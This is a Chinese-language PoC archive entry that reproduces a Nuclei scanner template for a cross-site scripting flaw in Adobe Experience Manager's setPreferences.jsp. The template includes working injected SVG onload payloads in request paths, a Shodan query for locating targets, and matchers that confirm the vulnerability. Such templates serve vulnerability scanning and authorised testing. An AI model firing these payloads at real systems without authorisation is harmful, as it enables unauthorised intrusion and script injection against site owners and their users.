---
title: 'aem-setpreferences-xss: Adobe Experience Manager - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: adobe
product: Adobe Experience Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-setpreferences-xss.yaml
biupoc_url: https://poc.biu.life/ti/cZlScPh7dUnkezFD155kNr5t9vQ1yUBaownZ1-iMla9JjI00hGWcMPQou4e06AkHMpAPZLkER0RRVf-1uNhJmo-Q-iBQHvvzv0659qgWWRS0KIh7yjL7Yyblv7c
references:
- https://s4e.io/tools/aem-setpreferences-xss-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/3225
- https://medium.com/@DrSecurityGuru/testing-xss-on-adobe-experience-manager-for-bug-bounty-hunters-fe9f76e48699
- https://github.com/Cappricio-Securities/aem-xss
- https://www.ddosi.org/one-fox-v5/
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/implementing/developing/introduction/security
---

# aem-setpreferences-xss: Adobe Experience Manager - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cZlScPh7dUnkezFD155kNr5t9vQ1yUBaownZ1-iMla9JjI00hGWcMPQou4e06AkHMpAPZLkER0RRVf-1uNhJmo-Q-iBQHvvzv0659qgWWRS0KIh7yjL7Yyblv7c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Adobe Experience Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe Experience Manager contains a cross-site scripting vulnerability via setPreferences.

## PoC

```yaml
id: aem-setpreferences-xss

info:
  name: Adobe Experience Manager - Cross-Site Scripting
  author: zinminphy0,dhiyaneshDK
  severity: high
  description: Adobe Experience Manager contains a cross-site scripting vulnerability via setPreferences.
  reference:
    - https://www.youtube.com/watch?v=VwLSUHNhrOw&t=142s
    - https://github.com/projectdiscovery/nuclei-templates/issues/3225
    - https://twitter.com/zin_min_phyo/status/1465394815042916352
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.component:"Adobe Experience Manager"
    product: experience_manager
    vendor: adobe
  tags: aem,xss,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/crx/de/setPreferences.jsp;%0A.html?language=en&keymap=<svg/onload=confirm(document.domain);>//a"
      - "{{BaseURL}}/content/crx/de/setPreferences.jsp;%0A.html?language=en&keymap=<svg/onload=confirm(document.domain);>//a"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<svg/onload=confirm(document.domain);>"
          - 'A JSONObject text must begin with'
        condition: and

      - type: status
        status:
          - 400
# digest: 490a00463044022033e8f9d0e51678cece886f18206dcc5ad445b4f021bbbd938c8a94692dfd990302207049b77ffaf57f4be444966e8f2b7ad570fd6056eba61a4a46ccbf588caba211:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-setpreferences-xss-adobe-experience-manager-cross-site-scripting.yaml`](../../pocs/2025/2025_aem-setpreferences-xss-adobe-experience-manager-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-setpreferences-xss.yaml
- https://s4e.io/tools/aem-setpreferences-xss-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/3225
- https://medium.com/@DrSecurityGuru/testing-xss-on-adobe-experience-manager-for-bug-bounty-hunters-fe9f76e48699
- https://github.com/Cappricio-Securities/aem-xss
- https://www.ddosi.org/one-fox-v5/
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/implementing/developing/introduction/security
